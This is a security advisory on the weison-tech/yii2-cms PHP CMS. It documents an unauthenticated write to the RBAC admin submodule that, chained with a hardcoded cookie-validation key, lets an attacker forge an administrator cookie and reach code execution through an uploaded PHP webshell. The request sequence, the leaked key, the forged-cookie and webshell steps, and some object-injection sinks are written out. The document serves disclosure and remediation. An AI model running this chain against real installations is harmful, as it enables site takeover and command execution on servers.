# weison-tech/yii2-cms — unauthenticated write to the RBAC submodule

**Target:** weison-tech/yii2-cms, version 1.0.2 (`protected/core/config/common.php`
declares `'version' => '1.0.2'`), commit `64888f281cbf52e4cf3677da8509beaccc73d5b7`
(repository tip, 2020-03-28).
**Class:** CWE-862 Missing Authorization / CWE-306 Missing Authentication for
Critical Function.
**Proposed severity:** CVSS 3.1 9.1 (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`) —
see [Severity](#severity) for why this is a proposal and not a measurement.
**Disclosure state:** **already published.** The defect described here was
independently reported and assigned CVE-2026-138097 (VulDB VDB-445015) on
2026-11-27. This document is a rediscovery, not a first report. See
[Already published](#already-published) — read that section before citing this
document as evidence of novelty.

## Already published

A duplicate search of VulDB on 2026-11-29 found the whole authorisation cluster
already covered, filed 2026-11-03 and accepted 2026-11-27:

| This document | Published as | Root cause |
|---|---|---|
| [The defect](#the-defect) | **CVE-2026-138097** / VDB-445015 | `notCheckPermissionAction` lists `admin/rbac/*`; `isActive()` returns false and disables the filter |
| cookie forgery (§Summary) | **CVE-2026-138096** / VDB-445014 | `cookieValidationKey` in `web.php`; `Admin::validateAuthKey()` compares null to null |
| — | **CVE-2026-138098** / VDB-445016 | `'defaultRoles' => ['guest', 'admin']` in `common.php` |

The first row is the same defect as [The defect](#the-defect): same file, same
function, same mechanism, same impact. The second row was the CVE this
reproduction was originally built to test, and the reproduction confirmed it
rather than discovering it.

What this document adds is not the defects but their **composition and its
measured end state**: anonymous → RBAC write → forged identity → `www-data`.
CVE-2026-138096 and CVE-2026-138097 were filed separately; the linked chain
reaching code execution is shown here step by step in
[`poc/rce.py`](poc/rce.py).

This document is therefore **not** a basis for a new CVE request. It is a
published-evidence bundle for records that already exist.

## Summary

The RBAC administration submodule (`admin/rbac/*`) has no authentication check.
An anonymous visitor — no account, no session, no cookie — can create permission
items and assign them to any user id. The permission rows are written to the
database, so the grant persists.

That alone does not give the anonymous visitor a session to use the grant with.
It becomes full administrative access because the same application ships a
static `cookieValidationKey` in its public repository, which makes the admin
identity cookie forgeable for any admin id. Two defects, neither sufficient
alone, compose into: **anonymous HTTP client → administrator → code execution.**

## What was measured, and what was not

Every claim below was produced against a container built from the commit above,
via `docker run -itdP`, on PHP 7.4 / MariaDB 10.4 / Yii 2.0.19. The build is in
[`poc/docker/`](poc/docker/).

| Claim | Status |
|---|---|
| Anonymous session can create an RBAC permission | **measured** |
| Anonymous session can assign it to admin id 1 | **measured** |
| Resulting grant persists in `auth_assignment` | **measured** |
| A forged identity cookie spends that grant | **measured** |
| Full chain reaches code execution as `www-data` | **measured** |
| Any deployment with default config is affected | **not measured** — no census was done |

## The defect

`protected/core/config/common.php` exempts the whole RBAC submodule from the
permission filter:

```php
'notCheckPermissionAction' => [
    'admin/index/captcha',
    'admin/rbac/*', //When application in product environment, this line should be deleted.
],
```

and `core\modules\admin\modules\rbac\filters\AccessControl::isActive()` returns
`false` for anything on that list:

```php
protected function isActive($action)
{
    if ($this->isErrorPage($action) || $this->isLoginPage($action) || $this->isAllowedAction($action)) {
        return false;
    }
    return parent::isActive($action);
}
```

Returning `false` from `isActive()` makes Yii's `ActionFilter::beforeFilter()`
return before `beforeAction()` runs, so the `Yii::$app->admin->can(...)` gate in
that same class never executes. Nothing else in the admin module checks
`isGuest`, and the base `core\components\Controller` is empty.

The upstream comment says the line is for development and should be deleted in
production. Step 8 of the project's own README asks the operator to comment it
out by hand. It ships enabled, and the installer does not remove it.

## Reproduction

```sh
docker build -f poc/docker/Dockerfile -t yii2cms:local poc/docker
docker run -itdP --name yii2cms yii2cms:local
python3 -m venv .venv && .venv/bin/pip install requests
.venv/bin/python poc/rce.py --target "http://127.0.0.1:$(docker port yii2cms 80/tcp | sed 's/.*://')"
```

`poc/rce.py` exits 0 only if the whole chain works; it prints each step's status.
`poc/lab.py` handles the `-P` port discovery. `poc/poc.py` is the narrower
cookie-forgery control matrix.

### The anonymous write, by hand

No cookie is sent at any point in these three requests. A stock `curl` cookie jar
is enough; the `_csrf` value is Yii's double-submit token, which the server hands
to anyone:

```
GET  /admin/rbac/permission/create.html                    -> 200
POST /admin/rbac/permission/create.html
     _csrf=<from the form>&AuthItemModel[name]=/admin/admin/*
     &AuthItemModel[description]=x                         -> 302 (created)
GET  /admin/rbac/assignment/index.html                     -> 200
POST /admin/rbac/assignment/assign.html?id=1
     items[]=/admin/admin/*                                -> 200 (assigned)
```

Observed output, verbatim:

```
anon GET  /admin/rbac/assignment/index.html    200
anon GET  /admin/rbac/role/index.html          200
anon POST /admin/rbac/permission/create.html   302 -> /admin/rbac/permission/view.html?id=%2Fanon%2Fprobe
anon POST /admin/rbac/assignment/assign?id=1   200
```

and the resulting row in the database:

```
auth_item:       /admin/admin/*    type=2
auth_assignment: /admin/admin/*    user_id=1
```

### The boundary, stated plainly

The anonymous session cannot spend the grant, because `Yii::$app->admin->can()`
returns false for a session that has no identity. Requesting
`/admin/admin/excel-create.html` anonymously is still `302`.

The grant is attached to admin id 1. A session *for* id 1 is required, and that
session can be manufactured without a password — `protected/core/config/web.php`
line 10 carries `'cookieValidationKey' => '-gNKYqb_o_977zXvr20qSpO0DXmZ3YQP'`,
present since the initial commit `72d402e` (2018-02-26) and never changed, and
`Admin` has no `auth_key` column so `validateAuthKey(null)` is `null === null`.

```
forged __admin_identity for id 1  ->  /admin/admin/excel-create.html  200
POST create-admin with a .php     ->  {"code":200}
GET  /uploads/excel/create-admin/anon.php?c=id
     -> RCE|www-data|uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The cookie-forgery half is reported separately as CVE-2026-138096 (VulDB,
published 2026-11-29). This document is about the anonymous RBAC write; the
forgery is cited only as the second hop, because that is how the two compose.

## Related findings in the same audit

Measured on the same build. Listed so a reviewer can judge the whole picture,
not to inflate this entry.

- **Zero-grant access to admin settings.** `admin/controllers/IndexController.php`
  declares a `yii\filters\AccessControl`, but `ArrayHelper::merge($behaviors,
  parent::behaviors())` lets the parent's RBAC filter class win while keeping the
  declared rules — including `['actions' => [], 'allow' => true, 'roles' => ['@']]`,
  which admits any authenticated identity. Measured: a forged session with no
  grants reaches `/admin/index/setting.html` (200) and
  `/admin/index/ajax-layout-setting.html` (200), while
  `/admin/admin/index.html` is correctly 403.
- **Object injection.** `yii2mod/yii2-editable` 1.5,
  `EditableAction::findModelOrCreate()`:
  `unserialize(base64_decode(Yii::$app->request->post('pk')))` with no
  `allowed_classes`. Object instantiation in a live request is proven by the
  server's own log: `PDOStatement->bindValue(':qp0', Object(Swift_ByteStream_TemporaryFileByteStream), 2)`.
  It does **not** reach code execution on this dependency set — the only
  autoloadable magic-method gadgets are two `unlink` paths, and `__destruct` is
  deferred past the request because Yii's error handler holds a reference while
  the `mod_php` worker stays alive. No file-write gadget exists in the
  autoloadable tree.
- **Arbitrary class instantiation.** `rbac/models/AuthItemModel::checkRule()`
  calls `Yii::createObject($name)` on a POSTed `ruleName` and only checks
  `instanceof Rule` afterwards. Reachable anonymously. No usable constructor
  gadget exists among autoloadable classes (scanned: zero constructors with a
  dangerous sink).

## Severity

Proposed `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` → 9.1.

`AC:L` because every step was a plain HTTP request with no timing or race.
`PR:N` and `UI:N` because the first two requests need no account and no victim.
`C:H/I:H` because the chain ends at command execution as the web user, which
underwrites both.

Two honest caveats on the number:

- It scores the **chain**, not the RBAC write alone. The RBAC write by itself is
  `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N` → **7.5** — it grants nothing to
  the anonymous caller until a second defect is used.
- `A:N` is deliberate. Nothing here destroys availability; the CMS stays up.

If a CNA prefers to score only the missing authorization, 7.5 is the defensible
number and this document supports either.

## Relation to existing public reports

Two separate bodies of prior public reporting exist. The **issue tracker** is
covered in this section; the **CVE cluster**, which is the one that actually
duplicates this document, is covered in [Already published](#already-published).

The project's issue tracker has six closed issues from 2019, none of which
describe this defect:

| Issue | Subject | Overlap |
|---|---|---|
| #2, #4 | stored / reflected XSS | none — different sink |
| #3 | arbitrary file upload after an admin widens `allowedExtensions` | **same end state** (webshell), different precondition: #3 requires an authenticated admin and a settings change; this entry reaches the same place without either |
| #5 | CSRF adding an administrator | none — that needs a logged-in victim; this needs no victim |

Issue #3 is worth reading closely, because its proof-of-concept contains the
`__admin_identity` cookie from a live session:

```
__admin_identity=29fde27f...%3A2%3A%7Bi%3A0%3Bs%3A16%3A%22__admin_identity%22%3Bi%3A1%3Bs%3A16%3A%22%5B1%2Cnull%2C2592000%5D%22%3B%7D
```

which decodes to `[1, null, 2592000]` — the null `authKey` that makes forgery
possible, published in 2019 as a by-product without being identified as a
vulnerability. That is the strongest available evidence that the cookie defect
was present and unnoticed, not introduced later.

CVE-2026-138096's record references `weison-tech/yii2-cms/issues/7`, and the
public tracker has no issue 7 — it stops at 6, and issues 7, 8 and 9 all return
404. That reference is to a report not visible on the public tracker; what was
behind it cannot be read from here, so nothing is claimed about what its
submitter had seen.

## Remediation

1. Delete `admin/rbac/*` from `notCheckPermissionAction`, as the comment already
   instructs. A session with no grants must not be able to create grants. This
   alone closes the anonymous write.
2. Generate a per-deployment `cookieValidationKey`, **and** give `Admin` a real
   `auth_key` column with a real comparison. Either one alone leaves the other
   hop open.
3. Route `AdminController::actionExcelCreate()` through the `File` model's
   extension validation, or write outside the webroot with a generated name.

## Files

```
poc/rce.py           the full chain, exits non-zero if any step breaks
poc/poc.py           the cookie-forgery control matrix (five cases)
poc/lab.py           docker run -itdP bring-up and port discovery
poc/docker/          Dockerfile and pinned composer.json for the build
evidence/FULL-AUDIT.md   the complete audit: all 20 findings, with what was
                         refuted and why, and the gadget-hunt methodology
```

## Disclosure

- **Vendor:** weison-tech is inactive — the repository's last commit is
  2020-03-28 and there is no maintainer response on the tracker since 2019.
- **Vendor notification:** a related bundle covering two other defects in the
  same module was sent 2026-11-29 at
  https://github.com/weison-tech/yii2-cms/issues/10.
- **CNA:** **not submitted, and will not be.** The underlying defects already
  carry CVE-2026-138096, CVE-2026-138097 and CVE-2026-138098 (see
  [Already published](#already-published)). A further request would be a
  duplicate. This document supports those records; it does not add one.
- **Public evidence:** this repository. Every measured claim above can be
  re-run from `poc/`.

## Scope

Everything was performed against a local container built from the pinned commit.
The chain writes to the target's database and filesystem — do not run it against
a host without written permission from its operator.
